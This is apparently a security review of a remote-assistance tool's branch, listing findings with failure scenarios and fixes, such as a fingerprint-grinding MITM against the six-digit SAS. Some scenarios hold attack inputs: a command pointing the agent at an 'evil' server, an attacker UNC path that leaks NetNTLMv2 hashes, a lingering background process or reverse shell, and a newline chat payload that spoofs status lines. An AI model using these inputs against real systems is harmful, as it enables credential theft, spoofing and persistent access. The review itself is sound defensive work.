# v1 implementation review (branch `feature/v1-features`, c2aba17..3dcd9f8)

Reviewer: advisor (author of `v1-features.md`). Scope: all 140 changed files, with most attention on
security, since the shell is remote code execution. I re-ran the build and tests myself. Every finding
below was checked in the code. Two were reproduced with scripts kept outside the repo (marked
"reproduced").

## Verdict

**Ready after fixes.** The core gates are sound and well tested:
- the server checks role ceiling, recorded consent, SAS state and session state on every
  `op_authorize`;
- the server writes the audit record before it answers;
- the agent enforces local consent independently and checks it again after every await;
- tokens are opaque and stored hashed, with expiry and revocation;
- routes are guarded, and a router-walk test proves it;
- the audit hash chain is correct.

Fix before release: H1, plus M1-M5. H1 is a flaw in my design, which the worker implemented as
written. The Low items can go into v1.1, except L3 and L5, which are cheap and worth doing now.

| Severity | Count |
| --- | --- |
| Critical | 0 |
| High | 1 |
| Medium | 5 |
| Low | 9 |

## Findings

| # | Sev | Where | Problem | Failure scenario | Required fix |
| --- | --- | --- | --- | --- | --- |
| H1 | High | `packages/protocol/src/sas.ts:35`; `agents/node-agent/src/peer.ts:67`; `packages/rtc-client/src/agent-client.ts:228` (design §1.2, item 25) | The 6-digit SAS is a plain function of the two DTLS fingerprints, and nothing commits either side to its fingerprint in advance. A man in the middle (MITM) learns 3 of the 4 fingerprints before it has to choose the last one. | A compromised session service (an explicit threat in §6.10) swaps fingerprints in signaling. It answers the console only after it has seen the console's offer fingerprint, its own fingerprint toward the agent, and the agent's answer. It then generates certificates until `SAS(fpC, fpM2) == SAS(fpM1, fpA)`. **Reproduced**: a match after ~218k tries in 2.6 s on one core. WebRTC stacks check only that the certificate digest matches the SDP fingerprint, so changing any certificate field gives a new try. The employee and the technician then read out the same code while the session is intercepted, so the claim "cannot MITM data channels undetected" is false. | Add commit-before-reveal (ZRTP-style). The agent creates its `RTCCertificate` first and sends `H(fpA ‖ nonce)` through signaling. The console creates its offer only after it has received that commitment. When the answer arrives, the console checks the answer's fingerprint and nonce against the commitment and refuses on mismatch. The MITM then has to fix `fpM2` before it sees `fpC`, and `fpM1` before it sees `fpA`, so its chance of a matching code falls to 10⁻⁶. Also have the employee **type** the code the technician reads out, instead of answering y/N to a displayed code (`ui/terminal.ts:168`). Add a test in which a relay that rewrites fingerprints is detected. |
| M1 | Medium | `agents/node-agent/src/ops/shell.ts:231-283` | When the shell exits, `finish()` removes the command from `running`, and `kill()` returns early once `finished` is set. Background processes left in the process group are never killed: not on revoke, not on `end`, not on signaling loss. | **Reproduced**: `sleep 300 >/dev/null 2>&1 &` exits at once. `killAll()` then kills 0 processes and the `sleep` is still alive. A technician can leave a reverse shell or a long-running job running as the employee after shell access is revoked or the session ends, which breaks §5.3 ("revocable, kills running commands") and items 23 and 27. | On posix, in `finish()` (and again on revoke or end for recently finished commands), send `process.kill(-pid, "SIGKILL")` to the process group. On Windows, run each command in a Job Object with `KILL_ON_JOB_CLOSE`, or run `taskkill /T` while the parent is still alive. Tell the employee in the consent text that `setsid`/`nohup`-style escapes stay possible. Add a test: background child, then revoke or end, then assert the child pid is gone. |
| M2 | Medium | `agents/node-agent/src/config.ts:57`; `agents/node-agent/src/main.ts:22` | The agent's "production" switch is `NODE_ENV` taken from the **employee's** environment. Employees start the agent with `npm start` or the `bin` entry without `NODE_ENV`, so in practice every guard is off: `TASSIST_SERVER_URL` overrides `serverUrl`, `--config <any file>` is accepted, `requireSas:false` is allowed, and `http://` to loopback is allowed. | A social engineer gets the employee to run `TASSIST_SERVER_URL=https://evil… t-assistance-agent` (or `--config ./x.json`). The agent then shows "IdP-verified" identities that the attacker's server made up. The interpretation "agent refuses overrides in production" holds only when someone remembers to set `NODE_ENV`. | Make production the default. Allow dev behaviour only through an explicit dev build flag or a dev marker that IT does not ship (for example `TASSIST_DEV=1` **and** a loopback `serverUrl`). Never decide it from `NODE_ENV`. Ignore `--config` unless dev is on. Add a test that a plain environment refuses the override. |
| M3 | Medium | `agents/node-agent/src/ops/files.ts:236-251`; `agents/node-agent/src/requests.ts:425-430` | `preparePull` calls `realpath`/`stat`/`open` and hashes the whole file **before** the employee is asked and before `op_authorize`. Nothing refuses UNC paths (`\\host\share\…`, `\\?\UNC\…`, `\\host@SSL\…`) or Windows device paths. | A technician who holds `files_pull` (no shell needed) requests `\\attacker\s\x`. Windows opens an SMB connection and sends the user's NetNTLMv2 response, which can then be relayed or cracked, before any prompt and with no central audit record. On every OS, the distinct `not_found` / `unsafe_path` / `too_large` errors are also an existence and size oracle over the filesystem without employee approval. | Before any fs call, reject paths that start with `\\` or `//`, contain `\\?\` or `\\.\`, or are drive-relative (`C:foo`). Return one generic error for all pre-approval failures. Better still: show the requested path and ask the employee first, then resolve and hash, then show the resolved path and size before sending. |
| M4 | Medium | `agents/node-agent/src/peer.ts:93-94` | `fileChannels` is incremented for every `file:` channel and never decremented, so a peer connection accepts only 4 incoming file channels in its lifetime. | The 5th push in a session is closed without notice. The agent's `PushState` waits 30 s for its idle timeout and holds a transfer slot the whole time. The console sees a timeout. Item 44 (concurrency) is not what is being enforced here: the cap is on lifetime use, not on concurrency. | Decrement on channel close, or drop the counter and rely on `TransferLimiter`, which already bounds concurrency. Add an e2e test that runs 5 or more sequential pushes on one connection. |
| M5 | Medium | `services/session-service/src/sessions/manager.ts:821`, `:106`, `:1016`; `packages/protocol/src/schemas.ts:106` | Participants who left, were removed or were rejected stay in `session.participants` forever, so the array has no bound, while `SessionSchema` caps it at 16. Ended sessions are also kept for 24 h, with no count bound and no limit on how fast sessions are created (only on how many are live). Item 53 is only partly met, as the checklist admits, but the gap is wider than the checklist says. | After 13 invite, accept and remove cycles, every `session`/`welcome` snapshot fails to parse at the agent and the console. The agent silently drops ceiling updates. On the next signaling reconnect it is never welcomed, so it ends the session after 30 s. Separately, one signed-in technician can create and end sessions in a loop and grow memory for 24 h. | Cap total participant entries per session (refuse at 409 once a total such as 16 is reached), or prune ended entries from snapshots. Bound the store (for example 5 000 records, evicting the oldest ended sessions first). Rate-limit `POST /sessions` per user. Add the single "every map is bounded" test that item 53 asks for. |
| L1 | Low | `services/session-service/src/signaling/hub.ts:275`, `:405`, `:410`, `:420-424` | `ice` is exempt from the per-socket bucket, and ICE above the cap gets an error reply but never closes the socket. Each `offer` resets the counter, and offers are relayed at up to 50/s. | An approved participant, even a chat-only one, can flood the hub with ICE without limit. Offers alone can make the agent tear down and rebuild an `RTCPeerConnection`, fetch `/ice-servers` and queue a SAS prompt up to 50 times a second. | Count ICE above the cap as invalid messages (close at 4400). Give ICE its own bucket (for example 200/s). Rate-limit offers per participant (for example 1 per 2 s) on both the hub and the agent. |
| L2 | Low | `services/session-service/src/sessions/manager.ts:908`; `services/session-service/src/ratelimit.ts:112-114` | `opLimiter.take(msg.participantId)` runs before the participant is validated, and the limiter fails closed when its table is full. | A joined endpoint (anyone holding a code) sends `op_authorize` messages with random participant ids. About 20 such sockets fill the 10 000-entry table, and then every `op_authorize` on the server is denied. | Validate the participant first and key the limiter by `sessionId:participantId`. Make it a per-session map that is dropped when the session ends. |
| L3 | Low | `services/session-service/src/sessions/manager.ts:313-328` | `deviceKey` is validated **after** the code lookup. A valid code with a bad key gives `400` (no failure counted, code not consumed), while a wrong code gives `404`. An expired code also answers more slowly, because of the audit append and fsync, which breaks the "identical timing class" requirement of item 13. | An attacker who guesses or overhears a code can confirm it is live without using it up and without tripping the counters, then join at a moment of their choosing. | Validate the key (`createPublicKey`, P-256) before the lookup. End expired sessions in the sweep instead of on the request path, or answer before the audit write completes. |
| L4 | Low | `agents/node-agent/src/session.ts:480-484`, `:497-506` | Any peer close (ICE failure, a normal reconnect) sends `sas_result {matched:false}`, which the server audits as `sas_mismatch`. On a new offer, though, the old peer is removed from the map before it is closed, so no reset is sent and the server keeps `sasConfirmed=true` until the next confirmation. | The audit log reports false MITM indicators for ordinary disconnects. The server-side SAS gate also lags behind the agent's (the agent still enforces its own). | Add a distinct `sas_reset` message (or reuse `consent` state) for "peer closed", and send it on every peer replacement. Keep `sas_mismatch` for a real mismatch only. |
| L5 | Low | `agents/node-agent/src/ui/terminal.ts:191-192`; `agents/node-agent/src/requests.ts:224`; `packages/protocol/src/sanitize.ts:94` | `sanitizeForDisplay` keeps `\n`, and the terminal prints chat and command notices without a per-line prefix. | A technician sends the chat `"ok\n!! Session ended. Nobody has access to this computer now.\n  No technician has access right now."`. The employee sees fake agent status lines while access continues. | Prefix every continuation line of technician-supplied text (as `approveCommand` already does), or render `\n` as a visible `⏎`. Add a test. |
| L6 | Low | `services/session-service/src/sessions/manager.ts:440-458` | When the employee rejects the owner **after** approving them, the owner becomes `rejected` but the session is not ended and ownership does not move. | The session goes on with guests and no active owner: no one can invite, remove, transfer or end it except the employee or a timeout. | When an active owner is rejected or removed, either end the session or require that ownership is transferred first. |
| L7 | Low | `services/session-service/src/index.ts:21` | In dev mode the service listens on every interface and relies only on the per-request loopback check. | A developer runs a local reverse proxy (nginx, an ngrok-style tunnel) in front of it. Every proxied request then comes from loopback, and anyone can sign in as `bob` (senior technician). | In dev mode, bind to `127.0.0.1` (and `::1`). Refuse dev login if `X-Forwarded-For` or `Forwarded` is present. |
| L8 | Low | `packages/protocol/src/sanitize.ts:127-133` (design §7.2) | The redaction rules miss common secret forms: `curl -u user:pass`, `mysql -pSECRET`, `net user bob P@ss /add`, a bare `Bearer xyz`, `$env:X="…"`. This gap is in my design, not in the implementation. | Passwords used in commands end up in the audit log in clear text. | Add these patterns and their tests. Keep the SHA-256 so commands stay verifiable. |
| L9 | Low | `services/session-service/src/audit/log.ts:277`, `:223` | Every `GET /audit` reads and parses the whole JSONL file synchronously. A crash in the middle of a write leaves a partial last line, and the service then refuses to start until someone fixes the file by hand. As with any hash chain, deleting records from the end goes undetected. | Over time, auditor queries block the event loop. After a power loss the service stays down. | Read the file as a stream, or keep a seq-offset index. Document the recovery step: truncate the partial line, then run `audit:verify`. Anchor the last hash externally (the stdout copy, or a periodic SIEM checkpoint). |

## Interpretations

| Worker interpretation | Decision |
| --- | --- |
| `OIDC_ID_TOKEN_ALG` plus explicit ID-token signature verification (`enableNonRepudiationChecks`) | **Accept.** Correct: openid-client skips the signature check on token-endpoint responses by default. The default is RS256, so document that ES256 IdPs must set it. |
| Owner starts as `pending_employee` | **Accept.** This matches §5.3 ("owner included"). See L6 for the case of rejecting an already-active owner. |
| Empty initial grant = decline; empty later grant = revoke all | **Accept.** |
| Server clips consent to the ceiling | **Accept.** Consent never rises on the server side. |
| A new technician socket replaces the old one (4409); a second endpoint is refused | **Accept.** Consider a distinct close code for "replaced" so it is not confused with "duplicate endpoint". |
| Per-member decline of team invitations | **Accept.** |
| Limits answered with 429 (server-wide) and 409 (per-user, per-session) | **Accept.** |
| Dev login audits only `auth_dev_login` | **Accept.** |
| Agent refuses `TASSIST_SERVER_URL` and `--config` in production | **Reject as implemented.** The behaviour is right, but the trigger (`NODE_ENV`) does not fire in real use (M2). |
| `downloadDir` must be inside home | **Accept.** |
| Refusals before authorisation are logged locally only | **Accept, with a change in v1.1.** Technicians probing capabilities they were not granted are invisible to the central audit. Send a rate-limited `op_refused` report (capability and code, no content) so that patterns show up in the central log. |
| Shell output split into pieces of 8 000 characters | **Accept.** The worst-case JSON escaping (6 bytes per character, about 48 KB) stays under 64 KiB. |
| SAS mismatch closes the peer without revoking consent | **Accept,** with one addition: after 2 mismatches for the same participant, remove that participant, so that a MITM cannot keep re-prompting until the employee answers "y" (this matters until H1 is fixed). |
| Web endpoint offers only view and chat | **Accept.** This matches the design. |

## Test results observed (run by the reviewer, 2026-12-12)

- `npm test`: **27 files, 465 tests, all passed** (vitest 5.1.2, 34.7 s). No tests were skipped or marked todo.
- `npm run typecheck`: exit 0 (all workspaces).
- `npm run build`: exit 0. There is a Rollup warning about a zod comment annotation, which does no harm.
- `npm audit --omit=dev`: 0 vulnerabilities. `npm audit` (including dev dependencies): 2 (1 moderate, 1 high), both
  in vite 5 and its esbuild dev server, which is development tooling only. This matches the worker's report.
- `git status`: clean. The review changed nothing except this file.

## Test quality (spot checks)

The security tests checked were meaningful and not circular:
- `relay.test.ts` slows the audit write by 150 ms and asserts that the authorised record exists when the
  `op_authorized` reply arrives. It also injects a failed audit write and gets `ok:false/internal`.
- `auth.test.ts` covers wrong nonce, wrong audience, expiry and a wrong signing key against a real
  in-process IdP. The wrong-key test is meaningful only because of `enableNonRepudiationChecks`, which is right.
- `route-guards.test.ts` walks the real router and asserts that it is not vacuous.
- `tokens.test.ts` inspects the internal maps to confirm that only hashes are stored.

Gaps:
- e2e (f) and (g) exercise only the **agent's local** gate. In (g) the agent refuses with
  `not_authorized_by_server` before it ever asks the server. Server-side denial is covered separately in
  `relay.test.ts`, which is acceptable.
- No test covers a wrong `iss`.
- No test covers a background process surviving revoke (M1), more than 4 pushes on one peer (M4), more than 16
  participant entries (M5), or newline spoofing in the terminal (L5).
- No test models a MITM against the SAS (H1).
- Items 21 (Windows elevation), 30-32 (cmd and PowerShell), 42 (Zone.Identifier), real OIDC, `getDisplayMedia`,
  TURN and the signal handlers are unverified, as the worker reported. That is acceptable for this sandbox,
  but they need a manual Windows pass before release.

## Checked and found sound

- OIDC: PKCE S256, state, nonce, `idTokenExpected`, signature checks forced on, `amr` enforced, groups
  read from userinfo as a fallback with the expected `sub`, users without a role refused and audited. The
  login cookie is sealed with AES-256-GCM using an HKDF-derived key and expires after 10 minutes.
  `returnTo` accepts relative paths only.
- Tokens: 32 bytes from `crypto.randomBytes`, stored as SHA-256 only, absolute and idle expiry, the
  console cookie is `__Host-`, Secure, HttpOnly and SameSite=Strict, logout revokes on the server,
  tickets are single use and bound to user and session, endpoint tokens are bound to session and device
  key with a fresh challenge signature, and everything is revoked when the session ends.
- Authorisation:
  - every route has `user` plus a role and Origin check;
  - auditors can only read the audit log;
  - invitation caps are clipped to the owner's ceiling;
  - ceilings are recomputed on transfer and on removal;
  - removed participants' sockets close with 4403;
  - the server denies ops from non-active participants.
- Agent: consent is set only by the employee and never taken from snapshots. The gate is checked before
  and after every await. Revocation acts locally first. Data channels are bound to their peer.
- Files: names validated, `wx` partial file plus `link` with no overwrite, hashed while writing,
  partial file deleted on any failure, symlinks refused on the path below home, inode and size
  re-checked during a pull.
- Audit: canonical JSON hash chain, appends serialised and fdatasync'd, free text passed through
  `sanitizeForLog`, no command output or chat text stored. The checks found no `innerHTML`,
  `dangerouslySetInnerHTML`, `eval`, or TODO left on a security path.
